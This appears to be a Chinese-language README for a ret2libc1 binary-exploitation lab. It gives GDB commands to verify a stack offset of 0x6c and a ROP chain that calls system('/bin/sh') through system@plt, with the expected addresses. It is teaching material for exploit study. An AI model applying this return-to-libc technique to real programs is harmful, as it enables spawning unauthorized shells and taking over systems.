# ret2libc1 GDB 验证脚本

在 `cases/ret2libc1` 目录下运行，并先按 `analysis.md` 获取
`target/ret2libc1`、激活项目虚拟环境。

## 1. 生成输入

```bash
python debug/make_inputs.py
```

## 2. 查看偏移

```bash
gdb -q ./target/ret2libc1 -batch -x debug/check_stack.gdb
```

应输出 `ebp - s = 0x6c`。

## 3. 查看 ROP 链

```bash
gdb -q ./target/ret2libc1 -batch -x debug/check_flow.gdb
```

在 `main` 的 `ret` 与 `system@plt` 处断下，应看到：

```text
first stack word = 0x8048460
at system@plt: [esp]=0xcccccccc [esp+4]=0x8048720
0x8048720: "/bin/sh"
```

即 `system("/bin/sh")` 的返回地址占位与参数都已在正确位置。
